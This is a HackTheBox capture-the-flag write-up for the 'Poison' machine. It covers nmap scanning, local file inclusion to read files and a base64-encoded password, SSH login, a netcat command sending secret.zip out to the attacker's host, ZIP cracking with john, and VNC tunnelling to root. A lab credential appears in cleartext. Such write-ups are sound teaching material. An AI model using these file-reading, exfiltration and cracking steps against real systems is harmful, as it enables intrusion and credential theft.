---
title: "Poison HackTheBox Writeup: LFI, ZIP Password Recovery and VNC"
description: >-
  Poison HackTheBox Medium Linux machine writeup covering Local File Inclusion
  (LFI), Cracking ZIP file, Abusing VNC - vncviewer (Privilege Escalation), with
  practical enumeration, exploitation, foothol
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - poison
  - local-file-inclusion-lfi
  - cracking-zip-file
  - abusing-vnc-vncviewer-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Poison

{% embed url="https://app.hackthebox.com/machines/Poison" %}

{% hint style="warning" %}
**Skills:**

* Local File Inclusion (LFI)
* Cracking ZIP file
* Abusing VNC - vncviewer (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2817).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2818).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.84 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2819).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap (22, 80):**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.10.84 -oN targeted 
```

<figure><img src="../../../.gitbook/assets/image (2820).png" alt=""><figcaption></figcaption></figure>

## Port 80 - FreeBSD

{% hint style="info" %}
FreeBSD is a popular open source free operating system based on the BSD version of the Unix operating system. FreeBSD has the reputation of being fast, stable and particularly suitable for operating as an Internet server or file server.
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (2821).png" alt=""><figcaption></figcaption></figure>

### **LFI Exploitation**

We identify a vulnerable parameter:

```
?file=FILE
```

<figure><img src="../../../.gitbook/assets/image (2822).png" alt=""><figcaption></figcaption></figure>

This allows us to read any file available on the system.

By remote `pwnbackup.txt`, we find a string indicating an encrypted password **13 times in base64**:

```
Vm0wd2QyUXlVWGxWV0d4WFlURndVRlpzWkZOalJsWjBUVlpPV0ZKc2JETlhhMk0xVmpKS1IySkVUbGhoTVVwVVZtcEdZV015U2tWVQpiR2hvVFZWd1ZWWnRjRWRUTWxKSVZtdGtXQXBpUm5CUFdWZDBSbVZHV25SalJYUlVUVlUxU1ZadGRGZFZaM0JwVmxad1dWWnRNVFJqCk1EQjRXa1prWVZKR1NsVlVWM040VGtaa2NtRkdaR2hWV0VKVVdXeGFTMVZHWkZoTlZGSlRDazFFUWpSV01qVlRZVEZLYzJOSVRsWmkKV0doNlZHeGFZVk5IVWtsVWJXaFdWMFZLVlZkWGVHRlRNbEY0VjI1U2ExSXdXbUZEYkZwelYyeG9XR0V4Y0hKWFZscExVakZPZEZKcwpaR2dLWVRCWk1GWkhkR0ZaVms1R1RsWmtZVkl5YUZkV01GWkxWbFprV0dWSFJsUk5WbkJZVmpKMGExWnRSWHBWYmtKRVlYcEdlVmxyClVsTldNREZ4Vm10NFYwMXVUak5hVm1SSFVqRldjd3BqUjJ0TFZXMDFRMkl4WkhOYVJGSlhUV3hLUjFSc1dtdFpWa2w1WVVaT1YwMUcKV2t4V2JGcHJWMGRXU0dSSGJFNWlSWEEyVmpKMFlXRXhXblJTV0hCV1ltczFSVmxzVm5kWFJsbDVDbVJIT1ZkTlJFWjRWbTEwTkZkRwpXbk5qUlhoV1lXdGFVRmw2UmxkamQzQlhZa2RPVEZkWGRHOVJiVlp6VjI1U2FsSlhVbGRVVmxwelRrWlplVTVWT1ZwV2EydzFXVlZhCmExWXdNVWNLVjJ0NFYySkdjR2hhUlZWNFZsWkdkR1JGTldoTmJtTjNWbXBLTUdJeFVYaGlSbVJWWVRKb1YxbHJWVEZTVm14elZteHcKVG1KR2NEQkRiVlpJVDFaa2FWWllRa3BYVmxadlpERlpkd3BOV0VaVFlrZG9hRlZzWkZOWFJsWnhVbXM1YW1RelFtaFZiVEZQVkVaawpXR1ZHV210TmJFWTBWakowVjFVeVNraFZiRnBWVmpOU00xcFhlRmRYUjFaSFdrWldhVkpZUW1GV2EyUXdDazVHU2tkalJGbExWRlZTCmMxSkdjRFpOUkd4RVdub3dPVU5uUFQwSwo
```

<figure><img src="../../../.gitbook/assets/image (2823).png" alt=""><figcaption></figcaption></figure>

Decryption with `echo`:

{% code overflow="wrap" %}
```bash
echo "Vm0wd2QyUXlVWGxWV0d4WFlURndVRlpzWkZOalJsWjBUVlpPV0ZKc2JETlhhMk0xVmpKS1IySkVUbGhoTVVwVVZtcEdZV015U2tWVQpiR2hvVFZWd1ZWWnRjRWRUTWxKSVZtdGtXQXBpUm5CUFdWZDBSbVZHV25SalJYUlVUVlUxU1ZadGRGZFZaM0JwVmxad1dWWnRNVFJqCk1EQjRXa1prWVZKR1NsVlVWM040VGtaa2NtRkdaR2hWV0VKVVdXeGFTMVZHWkZoTlZGSlRDazFFUWpSV01qVlRZVEZLYzJOSVRsWmkKV0doNlZHeGFZVk5IVWtsVWJXaFdWMFZLVlZkWGVHRlRNbEY0VjI1U2ExSXdXbUZEYkZwelYyeG9XR0V4Y0hKWFZscExVakZPZEZKcwpaR2dLWVRCWk1GWkhkR0ZaVms1R1RsWmtZVkl5YUZkV01GWkxWbFprV0dWSFJsUk5WbkJZVmpKMGExWnRSWHBWYmtKRVlYcEdlVmxyClVsTldNREZ4Vm10NFYwMXVUak5hVm1SSFVqRldjd3BqUjJ0TFZXMDFRMkl4WkhOYVJGSlhUV3hLUjFSc1dtdFpWa2w1WVVaT1YwMUcKV2t4V2JGcHJWMGRXU0dSSGJFNWlSWEEyVmpKMFlXRXhXblJTV0hCV1ltczFSVmxzVm5kWFJsbDVDbVJIT1ZkTlJFWjRWbTEwTkZkRwpXbk5qUlhoV1lXdGFVRmw2UmxkamQzQlhZa2RPVEZkWGRHOVJiVlp6VjI1U2FsSlhVbGRVVmxwelRrWlplVTVWT1ZwV2EydzFXVlZhCmExWXdNVWNLVjJ0NFYySkdjR2hhUlZWNFZsWkdkR1JGTldoTmJtTjNWbXBLTUdJeFVYaGlSbVJWWVRKb1YxbHJWVEZTVm14elZteHcKVG1KR2NEQkRiVlpJVDFaa2FWWllRa3BYVmxadlpERlpkd3BOV0VaVFlrZG9hRlZzWkZOWFJsWnhVbXM1YW1RelFtaFZiVEZQVkVaawpXR1ZHV210TmJFWTBWakowVjFVeVNraFZiRnBWVmpOU00xcFhlRmRYUjFaSFdrWldhVkpZUW1GV2EyUXdDazVHU2tkalJGbExWRlZTCmMxSkdjRFpOUkd4RVdub3dPVU5uUFQwSwo=" | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d; echo
```
{% endcode %}

The revealed password is:

* `Charix!2#4%6&8(0`

### **System user search**

We list `/etc/passwd` via the LFI and find the user **charix**.

<figure><img src="../../../.gitbook/assets/image (2824).png" alt=""><figcaption></figcaption></figure>

SSH connection with found credentials:

```bash
ssh charix@10.10.10.84 
```

<figure><img src="../../../.gitbook/assets/image (2825).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

Flag `user.txt` recovered

<figure><img src="../../../.gitbook/assets/image (2826).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

We find a file **secret.zip**.

#### **File Transfer with Netcat**

On our machine:

```bash
nc -nvlp 443 > secret.zip
cat secret.zip  | nc 10.10.14.50 443
```

The file is password protected.

<figure><img src="../../../.gitbook/assets/image (2827).png" alt=""><figcaption></figcaption></figure>

### **ZIP password crack**

**Extract the hash with `zip2john`**:

So we'll use zip2john to extract the hash

```bash
zip2john secret.zip > hash
```

**Password tracking with `john`**:

```bash
john -w:/usr/share/SecLists/Passwords/Leaked-Databases/rockyou.txt hash
```

**Result**: Not found

<figure><img src="../../../.gitbook/assets/image (2828).png" alt=""><figcaption></figcaption></figure>

We test the reuse of the password previously discovered:

<figure><img src="../../../.gitbook/assets/image (2829).png" alt=""><figcaption></figcaption></figure>

/_Success! /_/\*

`secret` file contains strange characters, suggesting an access key

### Exploitation 5800,5801,5900,5901 - VNC

We identify listening ports:

```bash
netstat -an | grep LISTEN
```

<figure><img src="../../../.gitbook/assets/image (2830).png" alt=""><figcaption></figcaption></figure>

#### **SSH tunnel to forward VNC ports**

```bash
ssh -L 5801:127.0.0.1:5801 -L 5901:127.0.0.1:5901 charix@10.10.10.84
```

<figure><img src="../../../.gitbook/assets/image (2831).png" alt=""><figcaption></figcaption></figure>

VNC Service Scan :

```bash
nmap -sV --script vnc-info,realvnc-auth-bypass,vnc-title -p 5801 127.0.0.1
nmap -sV --script vnc-info,realvnc-auth-bypass,vnc-title -p 5901 127.0.0.1
```

<figure><img src="../../../.gitbook/assets/image (2832).png" alt=""><figcaption></figcaption></figure>

#### **Login via vncviewer**

We use the password found in `secret.zip`:

```bash
vncviewer -passwd secret 127.0.0.1:5901
```

We get a **root access** on the machine!

<figure><img src="../../../.gitbook/assets/image (2833).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt

<figure><img src="../../../.gitbook/assets/image (2834).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2835).png" alt="" width="404"><figcaption></figcaption></figure>
